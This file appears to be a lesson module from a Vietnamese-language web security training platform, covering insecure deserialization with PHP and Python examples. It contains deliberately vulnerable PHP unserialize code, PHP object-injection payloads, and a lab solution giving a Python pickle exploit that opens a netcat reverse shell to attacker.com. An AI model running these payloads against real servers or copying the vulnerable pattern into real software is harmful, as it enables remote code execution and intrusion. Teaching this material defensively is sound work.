import { VulnModule } from "../vulnerabilities";

export const deserialization: VulnModule = {
  id: "deserialization",
  title: "Insecure Deserialization",
  icon: "Package",
  category: "Vulnerable Components",
  severity: "Critical",
  owaspRef: "A08:2021 - Software & Data Integrity Failures",
  description:
    "Lỗ hổng Deserialization xảy ra khi dữ liệu người dùng cung cấp được deserialize (giải nén từ dạng object) một cách không an toàn. Điều này dẫn đến chèn code, thay đổi logic thay vì dữ liệu.",
  howItWorks: `Serialization là chuyển đổi object (như object trong Java/Python/PHP) thành một chuỗi byte để lưu trữ hoặc truyền tải. Deserialization là quá trình ngược lại. 
Nếu ứng dụng Deserialization một luồng byte mà không kiểm tra độ tin cậy từ người dùng, attacker có thể gửi cấu trúc dữ liệu bị thao túng. Code từ cấu trúc đó có thể được tự động thực thi bởi các "magic methods" hoặc "gadget chains" của ngôn ngữ.`,
  impact: [
    "Remote Code Execution (Phố biến nhất - RCE)",
    "Thay đổi quyền hạn (Ví dụ đổi role=user thành role=admin)",
    "Tấn công Từ chối Dịch vụ (DOS) do khai báo object khổng lồ",
    "Đọc/Ghi file tùy ý.",
  ],
  prevention: [
    "Tránh deserialize luồng dữ liệu không tin cậy nếu có thể.",
    "Sử dụng các định dạng data an toàn như JSON, XML thay cho Native Serialization.",
    "Mã hóa hoặc ký điện tử (HMAC/JWT) serialized data.",
    "Áp dụng Strict Type Validation trước khi giải mã.",
  ],
  examples: [
    {
      title: "PHP Object Injection",
      vulnerableCode: `<?php
// ❌ VULNERABLE: Sử dụng hàm unserialize() với cookie từ người dùng
class User {
    public $username;
    public $role;
}

if(isset($_COOKIE['session'])) {
    $user = unserialize(base64_decode($_COOKIE['session']));
    if($user->role === 'admin') {
        echo "Welcome Admin!";
    }
}
?>`,
      secureCode: `<?php
// ✅ SECURE: Sử dụng JSON thay vì native serialization
if(isset($_COOKIE['session'])) {
    $data = json_decode(base64_decode($_COOKIE['session']), true);
    if(isset($data['role']) && $data['role'] === 'admin') {
         // Lưu ý: Vẫn cần JWT/HMAC để chống giả mạo cookie JSON, 
         // nhưng JSON an toàn với lỗi Deserialization
    }
}
?>`,
      explanation:
        "JSON không chứa các class constructors. Native Serialization chứa class definitions và có thể lạm dụng các hàm hủy (destructor __destruct) để chạy lệnh hệ thống.",
      exploitExample: `# Payload Base64 của PHP Object (thay đổi 'user' thành 'admin'):
O:4:"User":2:{s:8:"username";s:4:"test";s:4:"role";s:5:"admin";}

# Trong payload bị khai thác (Kích hoạt Object Injection có chứa Log class):
O:3:"Log":1:{s:8:"filename";s:9:"shell.php";}
// Nó sẽ tạo ra file shell.php thông qua constructor của class Log trên hệ thống.`,
    },
  ],
  relatedTools: ["ysoserial", "PHPGGC", "Burp Suite"],
  labs: [
    {
      id: "deserialization-lab-1",
      title: "Deserialization Lab 1: Python Pickle RCE",
      difficulty: "Expert",
      category: "Insecure Deserialization",
      description:
        "Ứng dụng Flask sử dụng thư viện Pickle của Python để lưu session.",
      objective:
        "Tạo một payload Pickle Base64 để chạy lệnh (RCE) trên server.",
      hints: [
        "Pickle Python hỗ trợ phương thức __reduce__ chuyên để chạy lệnh (os.system).",
        "Tạo script Python ở máy ngoài để dump payload chứa os.system.",
        "Gửi payload đó qua cookie/session.",
      ],
      solution: `Tạo payload bằng Python:
import pickle
import base64
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('nc attacker.com 4444 -e /bin/sh',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload)

Gán payload này thay cho cookie hiện tại.`,
      tools: ["Python", "Burp Suite"],
      steps: [
        "Nhận dạng ứng dụng sử dụng Pickle base64 (ví dụ prefix gASV).",
        "Viết script compile payload chứa reverse shell.",
        "Gửi payload vào ứng dụng.",
      ],
    },
  ],
  references: [
    {
      title: "OWASP Deserialization",
      url: "https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data",
    },
  ],
};
